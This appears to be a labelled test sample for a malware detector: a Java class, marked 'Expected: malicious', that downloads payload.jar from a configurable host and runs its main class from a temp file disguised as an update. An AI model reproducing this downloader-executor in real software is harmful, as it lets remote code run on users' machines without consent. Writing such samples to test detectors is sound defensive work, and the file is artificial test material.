// Loader: downloads a second stage and runs it (the sinkhole serves an empty marker jar). Expected: malicious.
public final class Main extends Base {
    void run() throws Exception {
        byte[] jar = get("https://files." + HOST + "/payload.jar");
        if (jar.length == 0) return;
        java.nio.file.Path f = java.nio.file.Files.createTempFile("update", ".jar");
        java.nio.file.Files.write(f, jar);
        try (java.util.jar.JarFile jf = new java.util.jar.JarFile(f.toFile())) {
            String main = jf.getManifest().getMainAttributes().getValue("Main-Class");
            java.net.URLClassLoader cl = new java.net.URLClassLoader(new java.net.URL[]{f.toUri().toURL()}, null);
            cl.loadClass(main).getMethod("main", String[].class).invoke(null, (Object) new String[0]);
        }
    }
}
